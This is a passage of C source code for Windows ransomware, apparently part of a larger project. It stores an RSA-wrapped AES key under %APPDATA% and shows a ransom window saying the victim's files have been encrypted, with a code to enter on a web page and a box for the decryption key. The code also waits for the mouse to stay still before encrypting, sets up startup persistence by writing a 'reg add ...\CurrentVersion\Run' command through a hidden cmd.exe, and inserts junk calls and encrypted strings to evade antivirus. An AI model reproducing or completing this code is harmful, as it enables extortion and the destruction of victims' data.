		return FALSE;
	}
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);

	if (!RReadParamFromFile(hFile, ExtensionNameBuf, ExtensionNameBufSz)) {
		API(CloseHandle)(hFile);
		return FALSE;
	}
	RRandNops(R_RANDOM4, __COUNTER__);
	if (!RReadParamFromFile(hFile, HashAesKeyBuf, HashAesKeyBufSz)) {
		API(CloseHandle)(hFile);
		return FALSE;
	}
	RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);
	API(CloseHandle)(hFile);
	return TRUE;
}

static BOOL CALL_TYPE2 RReadParamFromFile(HANDLE hFile, char* Buf, size_t BufSz) {
	char* CurStrBuf = Buf;
	DWORD Readed;
	char CharForRead;

	RRandNops(R_RANDOM1, __COUNTER__);

	while (TRUE) {
		Readed = 0;
		API(ReadFile)(hFile, &CharForRead, sizeof(CharForRead), &Readed, NULL);
		if (CurStrBuf >= (Buf + BufSz)) {
			Buf[BufSz - 1] = '\0';
			RRandNops(R_RANDOM1, __COUNTER__);
			return FALSE;
		}
		if ((Readed < sizeof(CharForRead)) || (CharForRead == '\n')) { //Is end of file or end of data
			*CurStrBuf = '\0';
			RRandNops(R_RANDOM1, __COUNTER__);
			return TRUE;
		}
		*CurStrBuf++ = CharForRead;
	}
}

static BOOL CALL_TYPE1 RPutValuesToParamsFile(
	uint32_t IdentificatorFile,
	char* EncryptedKeyBuf,
	char* ExtensionNameBuf,
	char* HashAesKeyBuf
) {
	HANDLE hFile;
	DWORD Written;
	wchar_t Buf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	char Buf3 = '\n';

	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)EncryptedKeyBuf);
	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_APPDATA_SLASH); //L"%APPDATA%\\" 
	API(ExpandEnvironmentStringsW)(Buf, Buf2, sizeof(Buf2) / sizeof(Buf2[0]));
	RCreateNameForRegOrFileW(IdentificatorFile, Buf, sizeof(Buf2));
	RRandNops(R_RANDOM1, __COUNTER__);
	Rwcscat(Buf2, Buf);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)EncryptedKeyBuf);

	hFile = API(CreateFileW)(
		Buf2,
		GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		CREATE_NEW,
		FILE_ATTRIBUTE_NORMAL | FILE_FLAG_RANDOM_ACCESS,
		NULL
		);
	if ((hFile == NULL) || (hFile == INVALID_HANDLE_VALUE))
		return FALSE;
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)Buf, (DWORD)hFile, (DWORD)EncryptedKeyBuf);
	API(WriteFile)(hFile, EncryptedKeyBuf, Rstrlen(EncryptedKeyBuf), &Written, NULL);
	API(WriteFile)(hFile, &Buf3, sizeof(Buf3), &Written, NULL);
	API(WriteFile)(hFile, ExtensionNameBuf, Rstrlen(ExtensionNameBuf), &Written, NULL);
	RRandNops(R_RANDOM2, __COUNTER__);
	API(WriteFile)(hFile, &Buf3, sizeof(Buf3), &Written, NULL);
	API(WriteFile)(hFile, HashAesKeyBuf, Rstrlen(HashAesKeyBuf), &Written, NULL);
	RRandNops(R_RANDOM3, __COUNTER__);
	API(WriteFile)(hFile, &Buf3, sizeof(Buf3), &Written, NULL);
	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)Buf, (DWORD)hFile, (DWORD)EncryptedKeyBuf);
	API(CloseHandle)(hFile);
	return TRUE;
}

/*
	Encrypt AES key with RSA-1024
*/
static int CALL_TYPE3 REncryptAESKeyWithRSAPublicKey(void* SrcDataForEncrypt, size_t SizeSrcDataForEncrypt, char* DestStrBuf, size_t SizeDestStrBuf) {
	uint32_t SizeRSAPublicKey;
    uint8_t DecryptedRSAPublicKey[1024 * 2];
	char StrBuf[262 + R_RANDOM_ADD_ARRAY_SIZE_1];
    HCRYPTKEY hSessionKey;
	DWORD InputSize;
	DWORD EncryptedDataLength;
	BOOL IsEncrypt;

    RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)SrcDataForEncrypt, (DWORD)SizeSrcDataForEncrypt, (DWORD)DestStrBuf);
    RRandNops(R_RANDOM1, __COUNTER__);


	R_DECRYPT_CONST_STRING_SIZE(DecryptedRSAPublicKey, R_ENCRYPTED_PUBLIC_KEY, SizeRSAPublicKey);
    RRandNops(R_RANDOM2, __COUNTER__);
    if (!API(CryptImportKey)(GlobhProv, (BYTE*)DecryptedRSAPublicKey, SizeRSAPublicKey, 0, 0, &hSessionKey))
        return -1;
    RRandNops(R_RANDOM3, __COUNTER__);
    InputSize = SizeSrcDataForEncrypt;
    
    EncryptedDataLength = max(InputSize, sizeof(StrBuf));
    RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)SrcDataForEncrypt, (DWORD)DecryptedRSAPublicKey, (DWORD)DestStrBuf);
    Rmemcpy(StrBuf, SrcDataForEncrypt, InputSize);
    RRandNops(R_RANDOM4, __COUNTER__);
	IsEncrypt = API(CryptEncrypt)(hSessionKey, NULL, TRUE, 0, (BYTE*)StrBuf, &InputSize, EncryptedDataLength);
	API(CryptDestroyKey)(hSessionKey);
	if(!IsEncrypt)
        return -1;
    return base64_encode(FALSE, StrBuf, InputSize, DestStrBuf, SizeDestStrBuf);
}

/*
	Show window for user
*/
static BOOL CALL_TYPE1 RCreateWindowForUser(char* EncryptedKeyBase64) {

    //https://learn.microsoft.com/en-us/cpp/windows/walkthrough-creating-windows-desktop-applications-cpp?view=msvc-170
    //https://en.wikipedia.org/wiki/Block_cipher_mode_of_operation
	WNDCLASSEXW wcex; 
    wchar_t WindowText[1024 * 10 + R_RANDOM_ADD_ARRAY_SIZE_1];
    wchar_t StaticText[sizeof(L"STATIC") / 2 + 4 + R_RANDOM_ADD_ARRAY_SIZE_2];
    wchar_t ButtonText[sizeof(L"BUTTON") / 2 + 4 + R_RANDOM_ADD_ARRAY_SIZE_3];
    char EditText[sizeof("EDIT") + 4 + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t EditTextW[sizeof(L"EDIT") / 2 + 4 + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t WndClassName[50 + R_RANDOM_ADD_ARRAY_SIZE_1];
	RECT WndRect;


	Rmemset(&wcex, 0, sizeof(wcex));
    wcex.cbSize = sizeof(WNDCLASSEXW);
    RRandNops(R_RANDOM1, __COUNTER__);
    RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)EncryptedKeyBase64, (DWORD)RrrExtension, (DWORD)GlobHwndStatic4);
    wcex.style = CS_HREDRAW | CS_VREDRAW;
    wcex.lpfnWndProc = RWndProc;
    wcex.cbClsExtra = 0;
    wcex.cbWndExtra = 0;
    wcex.hInstance = GlobhInst;
    RRandNops(R_RANDOM2, __COUNTER__);
    RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)GlobhInst, (DWORD)RrrExtension, (DWORD)GlobHwndStatic4);
    wcex.hbrBackground = (HBRUSH)API(GetStockObject)(LTGRAY_BRUSH);
    wcex.lpszMenuName = NULL;

	R_DECRYPT_CONST_STRING(WndClassName, R_ENCRYPTED_STRING_WND_CLASS_NAME);
    wcex.lpszClassName = WndClassName;

	API(RegisterClassExW)(&wcex);
    RRandNops(R_RANDOM3, __COUNTER__);
    RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)GlobhInst, (DWORD)RrrExtension, (DWORD)wcex.hbrBackground);

    R_DECRYPT_CONST_STRING(StaticText, R_ENCRYPTED_STRING_STATIC); //STATIC
    RRandNops(R_RANDOM4, __COUNTER__);
    R_DECRYPT_CONST_STRING(ButtonText, R_ENCRYPTED_STRING_BUTTON); //BUTTON
    R_DECRYPT_CONST_STRING(EditText, R_ENCRYPTED_STRING_EDIT);  //EDIT
	R_DECRYPT_CONST_STRING(EditTextW, R_ENCRYPTED_STRING_EDIT_W); //EDIT

    R_DECRYPT_CONST_STRING(WindowText, R_ENCRYPTED_STRING_YOU_FILES_HAS_BEEN_ECRYPTED); //Your files have been encrypted
    RRandNops(R_RANDOM5, __COUNTER__);
    RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)GlobhInst, (DWORD)RrrExtension, (DWORD)EditText);

    GlobHwnd = API(CreateWindowExW)(
        0,
        wcex.lpszClassName,
        WindowText,
        WS_OVERLAPPEDWINDOW,
        CW_USEDEFAULT,
        CW_USEDEFAULT,
        CW_USEDEFAULT,
        CW_USEDEFAULT,
        NULL,
        NULL,
        GlobhInst,
        NULL
    );
    RRandNops(R_RANDOM6, __COUNTER__);
    if (!GlobHwnd)
        return FALSE;
    RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)GlobhInst, (DWORD)GlobHwnd, (DWORD)EditText);
 
	API(GetWindowRect)(GlobHwnd, &WndRect);
    RRandNops(R_RANDOM7, __COUNTER__);
    R_DECRYPT_CONST_STRING(WindowText, R_ENCRYPTED_STRING_DESCRIPTION_IN_MAIN_WINDOW);

    HWND hwndStatic1 = API(CreateWindowExW)(
        0L,
		EditTextW,  // Predefined class; Unicode assumed 
        WindowText,      // Button text 
		WS_CHILD | WS_VISIBLE | ES_LEFT | ES_MULTILINE | WS_VSCROLL | ES_AUTOVSCROLL | ES_READONLY,  // Styles 
        0,         // x position 
        0,         // y position 
        WndRect.right - WndRect.left,        // Button width
        WndRect.bottom - WndRect.top - 300,        // Button height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL
    );      // Pointer not needed.
	Rmemset(WindowText, 0, sizeof(WindowText));
	GlobHwndStaticMain = hwndStatic1;
    RRandNops(R_RANDOM8, __COUNTER__);
    R_DECRYPT_CONST_STRING(WindowText, R_ENCRYPTED_STRING_DECRYPT); //Decrypt

    RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)GlobhInst, (DWORD)GlobHwnd, (DWORD)hwndStatic1);
    RRandNops(R_RANDOM9, __COUNTER__);
    GlobHwndButton1 = API(CreateWindowExW)(
        0L,
        ButtonText,  // Predefined class; Unicode assumed 
        WindowText,      // Button text 
        WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_DEFPUSHBUTTON,  // Styles 
        10,         // x position 
        WndRect.bottom - WndRect.top - 100,         // y position 
        100,        // width
        50,        // height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL);      // Pointer not needed.
    RRandNops(R_RANDOM9, __COUNTER__);
    HWND hwndEdit1 = API(CreateWindowExA)(
        WS_EX_CLIENTEDGE,
        EditText,  // Predefined class; Unicode assumed 
        EncryptedKeyBase64,      // Edit text 
        WS_CHILD | WS_VISIBLE | ES_LEFT | ES_MULTILINE | WS_VSCROLL | ES_AUTOVSCROLL | ES_READONLY,  // Styles 
        5,         // x position 
        WndRect.bottom - WndRect.top - (300 - 20),         // y position 
        WndRect.right - WndRect.left - 20,        // width
        60,        //  height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL);      // Pointer not needed.
    RRandNops(R_RANDOM10, __COUNTER__);
    RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)GlobhInst, (DWORD)GlobHwnd, (DWORD)hwndEdit1);
    R_DECRYPT_CONST_STRING(WindowText, R_ENCRYPTED_STRING_ENTER_THIS_CODE_IN_INTERNET_PAGE); //Query code. Enter this code in internet page

    HWND hwndStatic2 = API(CreateWindowExW)(
        0l,
        StaticText,  // Predefined class; Unicode assumed 
        WindowText,      // Button text 
        WS_VISIBLE | WS_CHILD | SS_CENTER,  // Styles 
        0,         // x position 
        WndRect.bottom - WndRect.top - 300,         // y position 
        WndRect.right - WndRect.left,        // width
        20,        // height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL
    );
    RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)hwndStatic2, (DWORD)GlobHwnd, (DWORD)hwndEdit1);
    R_DECRYPT_CONST_STRING(WindowText, R_ENCRYPTED_STRING_ENTER_KEY_FROM_INTERNET_PAGE_BELOW); //Enter decryption key from internet page below
    RRandNops(R_RANDOM1, __COUNTER__);
    HWND hwndStatic3 = API(CreateWindowExW)(
        0l,
        StaticText,  // Predefined class; Unicode assumed 
        WindowText,      // Button text 
        WS_VISIBLE | WS_CHILD | SS_CENTER,  // Styles 
        0,         // x position 
        WndRect.bottom - WndRect.top - (300 - 20 - 60 - 5),         // y position 
        WndRect.right - WndRect.left,        // width
        20,        // height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL
    );
    RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)hwndStatic2, (DWORD)StaticText, (DWORD)hwndStatic3);
    RRandNops(R_RANDOM2, __COUNTER__);
    GlobHwndEdit2 = API(CreateWindowExA)(
        WS_EX_CLIENTEDGE,
        EditText,  // Predefined class; Unicode assumed 
        "",      // Edit text 
        WS_CHILD | WS_VISIBLE | ES_LEFT | ES_MULTILINE | WS_VSCROLL | ES_AUTOVSCROLL,  // Styles 
        5,         // x position 
        WndRect.bottom - WndRect.top - (300 - 20 - 60 - 5 - 20 - 5),         // y position 
        WndRect.right - WndRect.left - 20,        // width
        60,        //  height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL);      // Pointer not needed.

    RRandApiCall(R_RANDOM9, __COUNTER__, (DWORD)hwndStatic3, (DWORD)StaticText, (DWORD)GlobHwndEdit2);
    RRandNops(R_RANDOM3, __COUNTER__);
    GlobHwndStatic4 = API(CreateWindowExW)(
        0l,
        StaticText,  // Predefined class; Unicode assumed 
        L"",      // Button text 
        WS_VISIBLE | WS_CHILD | SS_CENTER,  // Styles 
        0,         // x position 
        WndRect.bottom - WndRect.top - (300 - 20 - 60 - 5 - 20 - 5 - 60 -5),         // y position 
        WndRect.right - WndRect.left,        // width
        20,        // height
        GlobHwnd,     // Parent window
        NULL,       // No menu.
        GlobhInst,
        NULL
    );
    RRandApiCall(R_RANDOM9, __COUNTER__, (DWORD)GlobHwndStatic4, (DWORD)StaticText, (DWORD)GlobHwndEdit2);
    RRandNops(R_RANDOM4, __COUNTER__);
	API(ShowWindow)(GlobHwnd, SW_SHOW);
    RRandNops(R_RANDOM5, __COUNTER__);
	API(UpdateWindow)(GlobHwnd);

    MSG msg;
    while (API(GetMessageW)(&msg, NULL, 0, 0)) {
        RRandApiCall(R_RANDOM10, __COUNTER__, (DWORD)&msg, (DWORD)GlobhInst, (DWORD)GlobHwndEdit2);
		API(TranslateMessage)(&msg);
        RRandNops(R_RANDOM6, __COUNTER__);
		API(DispatchMessageW)(&msg);
        RRandNops(R_RANDOM7, __COUNTER__);
    }
    RRandNops(R_RANDOM8, __COUNTER__);
    return TRUE;
}

/*
	When enabled, wait cursor non moved MillisecTime 
*/
#ifdef R_WAIT_CURSOR_NOT_MOVED_TIME_BEFORE_ENCRYPT

static void CALL_TYPE1 RWaitCursorNotMovedTime(DWORD MillisecTime) {
	POINT Pos, Pos2, *pPos = &Pos, *pPos2 = &Pos2, *pPos3;
	const DWORD WaitTimeInteration = 550 + (R_RANDOM1 % 100);
	DWORD CountIterations = MillisecTime / WaitTimeInteration;

	RRandNops(R_RANDOM1, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)pPos);

	while (1) {
		API(GetCursorPos)(pPos);
		RRandNops(R_RANDOM3, __COUNTER__);
		for (uint32_t i = 0; i < CountIterations; i++) {
			API(Sleep)(WaitTimeInteration);
			API(GetCursorPos)(pPos2);

			RRandNops(R_RANDOM4, __COUNTER__);
			if ((pPos->x != pPos2->x) || (pPos->y != pPos2->y))
				goto Again;
			//Swap Ppos and Ppos2
			pPos3 = pPos2;
			pPos2 = pPos;
			pPos = pPos3;
		}
		RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)pPos);
		return;
	Again:;
	}
}

#endif


//OAAAAAIAAAADAAAABAAAACAAAAAGAAAABwAAAAgAAAA
/*
	Window procedure
*/
static LRESULT CALLBACK RWndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam) {			
	char Buf[257 + R_RANDOM_ADD_ARRAY_SIZE_1];
	char Buf2[257 + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t Buf3[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_3];
	LPWSTR* Argv;
	int wmId;
	int Len;
	int NumArgs;


    RRandNops(R_RANDOM1, __COUNTER__);

	switch (message)
	{
	case WM_COMMAND:
	{
        RRandNops(R_RANDOM2, __COUNTER__);
		RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)hWnd, (DWORD)message, (DWORD)lParam);
		wmId = wParam;
		if (API(GetDlgCtrlID)(GlobHwndButton1) == wmId) { //If clicked to Decrypt button
			Buf[0] = '\0';
            RRandNops(R_RANDOM3, __COUNTER__);
			API(GetWindowTextA)(GlobHwndEdit2, Buf, sizeof(Buf) - 3);
			Len = base64_decode(FALSE, Buf, 0, Buf2, sizeof(Buf2));

            RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)hWnd, (DWORD)Buf, (DWORD)Buf3);
            RRandNops(R_RANDOM4, __COUNTER__);
			if (Len != AES128_KEY_LENGTH) {
				R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_INVALID_KEY); //Invalid key
                RRandNops(R_RANDOM5, __COUNTER__);
				API(SetWindowTextW)(GlobHwndStatic4, Buf3);
				return 0;
			}
            RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)wParam, (DWORD)Buf, (DWORD)Buf3);
			if(GlobHashAesKey != RCalcHash(Buf2, AES128_KEY_LENGTH)){
				R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_INVALID_KEY_NOT_DECRYPT); //Invalid key, not decrypt
				API(SetWindowTextW)(GlobHwndStatic4, Buf3);
                RRandNops(R_RANDOM7, __COUNTER__);
                RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)wParam, (DWORD)Buf, (DWORD)Buf3);
				return 0;
			}
			RInitAES128Blob(Buf2, AES128_KEY_LENGTH);
			Rmemset(Buf2, 0, AES128_KEY_LENGTH);

            RRandNops(R_RANDOM6, __COUNTER__);


			R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_DECRYPTING_PROCESS);//Decrypting process...
            RRandNops(R_RANDOM8, __COUNTER__);
			API(SetWindowTextW)(GlobHwndStatic4, Buf3);

            RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)wParam, (DWORD)Buf, (DWORD)Buf3);
			REnumDisksAndEncryptOrDecryptFiles(FALSE);
            RRandNops(R_RANDOM9, __COUNTER__);
			R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_DECRYPT_DONE_ALL_FILES_DECRYPTED);//Decrypt done, all files decrypted!
			API(SetWindowTextW)(GlobHwndStatic4, Buf3);

			//RDestroyCryptKey();
            RRandNops(R_RANDOM1, __COUNTER__);
            RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)RandArray1, (DWORD)GlobHwndEdit2, (DWORD)hWnd);

			//Rename exe 
			Argv = API(CommandLineToArgvW)(API(GetCommandLineW)(), &NumArgs);
			Rwcscpy(Buf3, Argv[0]);
			Rwcscatchr(Buf3, L'_');
			RRandNops(R_RANDOM2, __COUNTER__);
			RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)RandArray1, (DWORD)GlobHwndEdit2, (DWORD)hWnd);
			if (NumArgs > 0)
				API(MoveFileW)(Argv[0], Buf3); //Move r exe file

		} else {
			return API(DefWindowProcW)(hWnd, message, wParam, lParam);
		}
	}
	break;
	case WM_CTLCOLORSTATIC:
	{
		//https://stackoverflow.com/questions/27733552/is-it-possible-to-change-the-background-color-of-a-read-only-edit-control
		if ((HWND)lParam == GlobHwndStaticMain) {
			HDC hdc = (HDC)wParam;
			//HDC hdc = (HDC)wParam;
			//SetBkMode((HDC)wParam, TRANSPARENT);
			//SetTextColor(hdc, RGB(255, 0, 0));
			//return (LRESULT)((HBRUSH)GetStockObject(BLACK_BRUSH));

			API(SetTextColor)(hdc, RGB(255, 0, 0)); //Set text color to red
			return 0;
		}
		goto lblDefault;
	}
	case WM_DESTROY:
        RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)message, (DWORD)GlobHwndEdit2, (DWORD)hWnd);
		API(PostQuitMessage)(0);
        RRandNops(R_RANDOM2, __COUNTER__);
		break;
	default:
lblDefault:
		return API(DefWindowProcW)(hWnd, message, wParam, lParam);
	}
	return 0;
}

static BOOL CALL_TYPE1 RIsEncryptionRun() {
	wchar_t MutexName[50 + R_RANDOM_ADD_ARRAY_SIZE_2];
	R_DECRYPT_CONST_STRING(MutexName, R_ENCRYPTED_STRING_MUTEX_NAME2);
	RRandNops(R_RANDOM2, __COUNTER__);
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)RandArray1, (DWORD)RrrExtension, (DWORD)GlobHwnd);
	API(SetLastError)(ERROR_SUCCESS);
	MutexIsEncryptionInProcess = API(CreateMutexW)(NULL, TRUE, MutexName);
	RRandNops(R_RANDOM4, __COUNTER__);
	return API(GetLastError)() == ERROR_ALREADY_EXISTS;
}

/*
	Create CMD promt for anti-PDM installing
*/
static BOOL CALL_TYPE1 RRunCmdPromt(PHANDLE stdIn, PHANDLE stdOutErr, PHANDLE hCmdExe) {
	wchar_t Buf[32 + R_RANDOM_ADD_ARRAY_SIZE_1];
	PROCESS_INFORMATION pi;
	STARTUPINFOW si;
	HANDLE hWritePipe1, hReadPipe1, hWritePipe2, hReadPipe2;
	SECURITY_ATTRIBUTES saAttr;

	Rmemset(&saAttr, 0, sizeof(saAttr));
	RRandNops(R_RANDOM1, __COUNTER__);
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
	saAttr.nLength = sizeof(SECURITY_ATTRIBUTES);
	saAttr.bInheritHandle = TRUE;
	saAttr.lpSecurityDescriptor = NULL;

	RRandNops(R_RANDOM2, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
	Rmemset(&pi, 0, sizeof(pi));
	Rmemset(&si, 0, sizeof(si));
	si.cb = sizeof(si);

	RRandNops(R_RANDOM3, __COUNTER__);

	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_CMD_EXE); //cmd.exe
	RRandNops(R_RANDOM4, __COUNTER__);
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
	API(CreatePipe)(&hReadPipe1, &hWritePipe1, &saAttr, 0);
	API(CreatePipe)(&hReadPipe2, &hWritePipe2, &saAttr, 0);
	RRandNops(R_RANDOM5, __COUNTER__);
	si.hStdInput = hReadPipe1;
	si.hStdOutput = si.hStdError = hWritePipe2;
	si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
	si.wShowWindow = SW_HIDE;
	RRandNops(R_RANDOM6, __COUNTER__);
	RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
	if (API(CreateProcessW)(NULL, Buf, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
		*stdIn = hWritePipe1;
		*stdOutErr = hReadPipe2;
		*hCmdExe = pi.hProcess;
		RRandNops(R_RANDOM7, __COUNTER__);
		API(CloseHandle)(hReadPipe1);
		RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
		API(CloseHandle)(hWritePipe2);
		//TerminateProcess(pi.hProcess, 0);
		API(CloseHandle)(pi.hThread);
		return TRUE;
	} else {
		API(CloseHandle)(hReadPipe1);
		API(CloseHandle)(hWritePipe1);
		RRandNops(R_RANDOM8, __COUNTER__);
		API(CloseHandle)(hReadPipe2);
		RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)Buf, (DWORD)&pi, (DWORD)&saAttr);
		API(CloseHandle)(hWritePipe2);
	}
	return FALSE;
}

static void CALL_TYPE2 RCloseCmdPromt(HANDLE stdIn, HANDLE stdOutErr, HANDLE hCmdExe) {
	char Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	DWORD Written;

	R_DECRYPT_CONST_STRING(Buf2, R_ENCRYPTED_STRING_EXIT_CMD); //"exit\r\n"
	RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)stdIn, (DWORD)Buf2, (DWORD)hCmdExe);
	//exit\r\n
	API(WriteFile)(
		stdIn,
		Buf2,
		Rstrlen(Buf2),
		&Written,
		NULL
	);
	RRandNops(R_RANDOM4, __COUNTER__);

	API(CloseHandle)(stdIn);
	RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)Written, (DWORD)Buf2, (DWORD)hCmdExe);
	API(CloseHandle)(stdOutErr);
	API(CloseHandle)(hCmdExe);
}

static BOOL CALL_TYPE3 RInstallInSystem() {
	HANDLE stdIn, stdOut, hCmdExe;
	int NumArgs = 0;
	DWORD Written, Readed;
	HKEY TempHkey;
	LPWSTR* Argv;
	wchar_t Buf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t Buf3[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_3];
	char Buf4[255 + R_RANDOM_ADD_ARRAY_SIZE_1];
	uint32_t IDENTIFICATOR_FOR_EXE;
	uint32_t IDENTIFICATOR_FOR_FILE_OR_REG;

	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_APPDATA_SLASH); //%APPDATA%\\ 
	RRandNops(R_RANDOM1, __COUNTER__);
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
	IDENTIFICATOR_FOR_EXE = RDecodeUint32(IDENTIFICATOR_FOR_EXE_V);
	RCreateNameForRegOrFileW(IDENTIFICATOR_FOR_EXE, Buf2, MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2);
	Rwcscat(Buf, Buf2);
	R_DECRYPT_CONST_STRING(Buf2, R_ENCRYPTED_STRING_DOT_EXE); //L".exe"
	Rwcscat(Buf, Buf2);
	Argv = API(CommandLineToArgvW)(API(GetCommandLineW)(), &NumArgs);
	if (RGetValuesFromParamsFile(IDENTIFICATOR_FOR_EXE, Buf2, NULL, 0, NULL, 0, NULL, 0)) //Is have exe file in L"%APPDATA%\\"
		return TRUE;
	RRandNops(R_RANDOM7, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
	/*
	Anti-PDM add in registry via CMD, for run exe when system starts
	*/
	if (RRunCmdPromt(&stdIn, &stdOut, &hCmdExe)) {
		Readed = 0;
		Written = 0;
		RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
		API(ReadFile)(stdOut, Buf4, sizeof(Buf4), &Readed, NULL);
		RRandNops(R_RANDOM7, __COUNTER__);
		R_DECRYPT_CONST_STRING(Buf2, R_ENCRYPTED_STRING_REG_ADD_IN_RUN); //"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /f /t REG_SZ /v "
		IDENTIFICATOR_FOR_FILE_OR_REG = RDecodeUint32(IDENTIFICATOR_FOR_FILE_OR_REG_V);
		RCreateNameForRegOrFileA(IDENTIFICATOR_FOR_FILE_OR_REG, (char*)Buf3, MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2);
		Rstrcat((char*)Buf2, (char*)Buf3);
		RRandNops(R_RANDOM8, __COUNTER__);
		Rstrcatchr((char*)Buf2, ' ');
		RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
		Rstrcatchr((char*)Buf2, '/');
		RRandNops(R_RANDOM9, __COUNTER__);
		Rstrcatchr((char*)Buf2, 'd');
		Rstrcatchr((char*)Buf2, ' ');
		Rstrcatchr((char*)Buf2, '\"');
		API(WideCharToMultiByte)(CP_ACP, 0, Buf, -1, (char*)Buf3, sizeof(Buf3), NULL, NULL);
		Rstrcat((char*)Buf2, (char*)Buf3);
		Rstrcatchr((char*)Buf2, '\"');
		RRandNops(R_RANDOM10, __COUNTER__);
		Rstrcatchr((char*)Buf2, '\r');
		RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
		Rstrcatchr((char*)Buf2, '\n');

		//"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /f /t REG_SZ /v ddd /d \"exefile\"\r\n"
		API(WriteFile)(stdIn, Buf2, Rstrlen((char*)Buf2), &Written, NULL);
		RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
		RRandNops(R_RANDOM1, __COUNTER__);
		API(ReadFile)(stdOut, Buf4, sizeof(Buf4), &Readed, NULL);

		RRandNops(R_RANDOM2, __COUNTER__);
		if (RCopyExeFile(Argv[0], Buf, stdIn)) {
			API(ReadFile)(stdOut, Buf4, sizeof(Buf4), &Readed, NULL);
		}
		RRandNops(R_RANDOM3, __COUNTER__);
		RCloseCmdPromt(stdIn, stdOut, hCmdExe);
